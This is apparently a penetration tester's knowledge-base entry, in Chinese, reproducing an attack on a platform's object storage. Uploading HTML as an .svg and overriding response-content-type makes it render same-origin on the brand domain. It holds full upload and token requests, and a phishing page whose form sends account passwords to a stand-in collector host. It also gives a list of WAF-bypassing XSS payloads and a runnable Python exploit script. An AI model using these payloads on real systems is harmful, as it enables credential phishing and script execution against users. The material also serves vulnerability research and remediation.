# 对象存储 response-content-type 可任意覆盖 → 白名单后缀承载 HTML 在平台主域同源渲染

## 一句话结论

「上传只能写公有桶、回读恒 `application/octet-stream` + `nosniff`，所以浏览器不会渲染」这条定级依据经常是**错的**。S3 兼容网关（MinIO / 阿里云 OSS / 自建 `/oss` 反代）普遍支持 `response-content-type` 等**响应头覆盖查询参数**：给回读 URL 追加 `?response-content-type=text/html`，`.svg` 对象即按 HTML 返回并被浏览器渲染。于是「任意内容写公有桶」直接升级为「在平台品牌主域**同源**渲染任意 HTML / 执行脚本」，可托管账号密码钓鱼页、虚假公告页，并读取该源下的 `localStorage` / cookie。

本条目对应 finding 729（task#158），其上游是 finding 720（imgCertExt 上传族任意内容写入，见 kb#724）。

---

## 一、前置条件

- 目标存在「上传 → 匿名可回读」的对象存储面：任意低权账号（普通注册玩家、游客、零凭据）能写入，且落盘 URL 无需凭据即可 GET。
- 白名单里至少放行一个**非脚本后缀**（`.svg` / `.png` / `.mp4` / `.txt` 均可，`.svg` 最佳：语义上"是图片"，浏览器与审核都更宽松）。
- 目标存储网关未禁用响应头覆盖参数（默认 MinIO 支持；OSS/自建反代多数支持）。
- 本文实测样例的凭据前置：一枚**免费自注册**普通玩家账号（`regType=1` 明文注册，无需实名/KYC/绑卡/充值）+ `/api/saas-auth/oauth/token` 取得的 bearer token + 前端公开的 `Authorization: Basic <base64("h5:<secret>")>`（从 H5 混淆 JS `$p()` 取，**不要写死**）。

## 二、复现链路

### Step 0 · 取普通玩家令牌

```http
POST /api/saas-auth/oauth/token HTTP/1.1
Host: <HOST>
Authorization: Basic <base64("h5:<secret>")>
Content-Type: application/x-www-form-urlencoded

grant_type=password&username=<u>&password=<p>&scope=all&device-key=&device-type=1
```
→ `200 {"access_token":"<JWT>", ...}`

### Step 1 · 把完整 HTML 以 `.svg` 后缀写入对象存储

关键点：`fileContent` 是**裸 base64**（不带 `data:` 前缀）；`fileFormat` 只是白名单判断用的字符串，与真实内容无关；服务端既不校验后缀-内容一致性，也不嗅探内容。

```http
POST /api/saas-player/player/imgCertExt/upload-file HTTP/1.1
Host: <HOST>
Authorization: Basic <base64("h5:<secret>")>
Saas-Auth: bearer <JWT>
Content-Type: application/json

{"fileName":"p.svg","fileFormat":"image/svg+xml","fileContent":"<base64 of 下面的 HTML>"}
```

HTML 载荷（含指向外部的采集表单，实测未被任何清洗/改写）：

```html
<!DOCTYPE html><html><head><meta charset="utf-8"><title>Security Update</title></head>
<body><h2>Account verification required</h2>
<form action="https://collect.example.org/login" method="POST">
<input name="account"><input name="password" type="password"><button>Continue</button>
</form></body></html>
```

响应：
```json
{"code":200,"success":true,"data":"/oss/general-template/upload/20261109/28981516/imgCertCenter/22a9c3dc4bc94fb6826529ea11149044.svg","msg":"操作成功"}
```

> 同族端点：`upload-qr-code`（body 多一个 `type:1`，落 `.../template/upload/<date>/<pid>/imgCertCenter/`）、`upload`。三个都试。

### Step 2 · Content-Type 覆盖，把对象按 text/html 拉回（关键升级点）

```http
GET /oss/general-template/upload/20261109/28981516/imgCertCenter/22a9c3dc4bc94fb6826529ea11149044.svg?response-content-type=text/html HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0 ... Chrome/130.0.0.0
（无 Cookie / 无 Authorization / 无 Referer）
```

```http
HTTP/1.1 200
Content-Type: text/html
X-Content-Type-Options: nosniff
Content-Length: 300

<!DOCTYPE html><html><head><meta charset="utf-8"><title>Security Update</title></head>...
```

对照与变体（同一对象，只改查询参数）：

| 请求 | 回读响应头 | 结论 |
|---|---|---|
| `GET <obj>`（无参数） | `application/octet-stream` + `nosniff` | 基线，上游据此误判"不可渲染" |
| `GET <obj>?response-content-type=text/html` | `text/html` | **升级成立** |
| `GET <obj>?response-content-type=image/svg%2Bxml` | `image/svg+xml` | 证明取值完全由客户端决定 |

> **坑**：回读时绝不能带 `Authorization: Basic ...` —— 会被对象网关当成 S3 签名请求，回 `400 InvalidRequest: Please use AWS4-HMAC-SHA256`。去掉该头即 200。

curl 一行：

```bash
curl -sk --tlsv1.2 --tls-max 1.2 \
  "https://<HOST>/oss/general-template/upload/<date>/<pid>/imgCertCenter/<32hex>.svg?response-content-type=text/html" \
  -D - -o body.html
# 判据：Content-Type: text/html 且 body.html 逐字节等于上传的 HTML
```

### Step 3 · WAF 绕过取脚本载体（字面 <script>/onerror= 全 403）

上传侧 WAF（本例为雷池）对字面危险串直接回 `403`（拦截页 ≈15209B）。以下**字面形态确认被拦**：
`<script>`、`<img onerror=>`、`<body onload=>`、`<a javascript:>`、`<iframe srcdoc=>`、`<iframe src=>`、meta refresh、`<object data=>`、`xlink:href=javascript:`、`formaction=javascript:`。

以下变体 **200 落盘 + 回读 200 `text/html`**（正文原样）：

| 编号 | 载荷形态 | 长度 |
|---|---|---|
| W1 | `<img src=x on&#101;rror="document.body.setAttribute('data-pwned','720')">` | 73B |
| W2 | `<img src=x ONERROR="...">`（事件名大小写） | 68B |
| W3 | `<details open ontoggle="...">` | 83B |
| W4 | `<input autofocus onfocus="...">` | 74B |
| W5 | `<marquee onstart="...">` | 77B |
| W11 | `<body on&#108;oad="...">`（实体编码 onload） | 75B |
| W14 | `<math><mtext><table><mglyph><style><img src=x onerror=...>` 嵌套 mXSS 载体 | 103B |
| W15 | `<xmp><script>x</script></xmp>` | 29B |
| W16 | `<noscript><p title="</noscript><img src=x onerror=...>">` | 99B |
| W6 | SVG `<animate onbegin>` | 200 落盘 |
| W7 | SVG `<handler type="application/ecmascript">` | 200 落盘 |
| W8 | `<video><source onerror=...>` | 200 落盘 |

完整上传示例：

```http
POST /api/saas-player/player/imgCertExt/upload-file HTTP/1.1
Host: <HOST>
Authorization: Basic <base64("h5:<secret>")>
Saas-Auth: bearer <JWT>
Content-Type: application/json

{"fileName":"w1.svg","fileFormat":"image/svg+xml","fileContent":"<base64 of: <img src=x on&#101;rror=\"document.body.setAttribute('data-pwned','720')\">>"}
```
→ `200 {"code":200,"data":"/oss/.../321615ba31634285a2ae1777835071ab.svg"}`
回读该 URL `?response-content-type=text/html` → `200 Content-Type: text/html, len=73`，正文原样。

判据：**上传 200 + 回读 CT=text/html + 正文逐字节相等 = 成立**。

## 三、为什么不能停在"octet-stream"

| 现象 | 错误的结论 | 正确的动作 |
|---|---|---|
| 裸 GET 回 `octet-stream` + nosniff | "不可渲染，最多 low" | 继续追加 `response-content-type` 等覆盖参数再测 |
| 含 `<script>` 回 403 | "WAF 挡住了，XSS 不成立" | 换实体编码/大小写/冷门标签/断裂标签，12 个变体里常有过 |
| 落盘目录无解释器 | "不是 RCE，所以没事" | 不是 RCE ≠ 无害：同源 HTML 渲染即可钓鱼 + 读 localStorage |

## 四、影响（如实）

1. **品牌域钓鱼页**：页面托管在平台自身域名/证书/备案主体下，社工可信度极高；实测外链表单 action 未被清洗。
2. **同源脚本执行面**：`.svg` 对象在 `text/html` 下按 HTML 解析，页面内 JS 处于平台主源，可读取该源 `localStorage` / cookie。若该源下有资金类接口且鉴权偏弱（自签 JWT、会话一致性弱校验等），可放大到账务风险。
3. **恶意内容分发**：白名单后缀可伪装（`.svg/.png/.mp4`），内容不受约束，上传者无删除接口，留存不可控。
4. **未取得（如实）**：落盘目录不是可执行 Web 根（对象存储网关直出，无脚本解释器）→ **不是 RCE**；桶不可匿名列举（`307 → :9001 / 502`、随机键 `404 NoSuchKey`）→ **无跨用户读取**。

## 五、证伪条件（不成立的长什么样）

- 删掉 `response-content-type` 后服务端**拒绝返回该对象**；或
- 对任意 `response-*` 参数回 `400` / 完全忽略；或
- 无论怎么传，响应头**恒为** `application/octet-stream`（且无 `Content-Disposition: inline` 等其它可渲染路径）；

以上任一命中 ⇒ 本结论不成立，退回「任意文件写入（medium）」。实测三种取值均成功改写，证伪条件未命中。

另：DOM 层渲染证据最好用真实浏览器补一拍。本例 chromium headless 因环境 mitm 代理认证冲突（407 / SSL EOF）未取到目标 DOM，只对 `data:` URI 对照成功，故以「服务端实回 `text/html` + 正文逐字节相同」为硬证据（对浏览器而言这已足够触发解析）。

## 六、失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 回读 400 `Please use AWS4-HMAC-SHA256` | 回读误带 `Authorization: Basic`，去掉 |
| 回读 403 且体积很大（≈15KB） | 内容触发 WAF，换实体编码/冷门标签变体 |
| 上传 200 但 body `{"code":400,"msg":"...仅支持的格式为：JPG,JPEG,BMP,PNG,GIF,SVG,WEBP,MP3,MP4,AVIFS,AVIF"}` | 白名单按 `fileFormat` 字符串判断，改成白名单内 MIME，`fileName` 后缀随意 |
| `59B {"msg":"非法请求"}` | 缺 `Origin-Domain: <主站域名>`（同族 saas-player 接口） |
| `{"code":10001,"msg":"缺失令牌,鉴权失败"}` | `Saas-Auth` 未带，或写成大写 `Bearer`（本族要小写 `bearer ` + 空格） |
| `UNEXPECTED_EOF_WHILE_READING` | 边缘强制 TLS1.2，`requests` 用 `ssl_maximum_version=TLSv1.2`，curl 用 `--tlsv1.2 --tls-max 1.2` |
| 上传 404/405 | 换同族端点（`upload-qr-code` 需 `type:1`、`upload`）或换 JSON→multipart 形态 |

## 七、最小复现脚本骨架（python）

```python
import base64, requests, urllib3
from requests.adapters import HTTPAdapter
from urllib3.util.ssl_ import create_urllib3_context
urllib3.disable_warnings()

class TLS12(HTTPAdapter):
    def init_poolmanager(self, *a, **kw):
        ctx = create_urllib3_context(); ctx.maximum_version = __import__("ssl").TLSVersion.TLSv1_2
        kw["ssl_context"] = ctx; super().init_poolmanager(*a, **kw)

HOST = "https://<HOST>"
BASIC = "<base64(\"h5:<secret>\")>"
s = requests.Session(); s.mount("https://", TLS12()); s.verify = False
H = {"Authorization": "Basic " + BASIC}

tok = s.post(f"{HOST}/api/saas-auth/oauth/token", headers={**H, "Content-Type": "application/x-www-form-urlencoded"},
             data={"grant_type":"password","username":"<u>","password":"<p>","scope":"all",
                   "device-key":"","device-type":"1"}, timeout=20).json()["access_token"]
HU = {**H, "Saas-Auth": "bearer " + tok, "Content-Type": "application/json"}

html = b'<!DOCTYPE html><html><head><meta charset="utf-8"><title>Security Update</title></head><body><h2>Account verification required</h2><form action="https://collect.example.org/login" method="POST"><input name="account"><input name="password" type="password"><button>Continue</button></form></body></html>'
r = s.post(f"{HOST}/api/saas-player/player/imgCertExt/upload-file", headers=HU, timeout=20,
           json={"fileName":"p.svg","fileFormat":"image/svg+xml",
                 "fileContent": base64.b64encode(html).decode()}).json()
path = r["data"]                                   # /oss/.../<hex>.svg

# 基线（不带 Authorization！）
b = s.get(HOST + path, timeout=20)
print("baseline", b.status_code, b.headers.get("Content-Type"))
# 覆盖
o = s.get(HOST + path + "?response-content-type=text/html", timeout=20)
print("override", o.status_code, o.headers.get("Content-Type"), len(o.content))
print("renderable =", o.headers.get("Content-Type","").startswith("text/html") and o.content == html)
```

## 八、关联

- 上游上传面（本文档的上传端点、头族、白名单探边、TLS1.2 约定）：kb#724 `saas-player-imgcertext-upload-any-ext-any-content-public-oss`
- 同族「上传 → 公有桶」对照：kb#554 / #608 / #682（/hall/api 零凭据写入 OSS）、kb#669（2g93 零认证上传）
- 对象存储匿名读判定矩阵：kb#504（ListBucket 403 / GetObject 放行语义区分）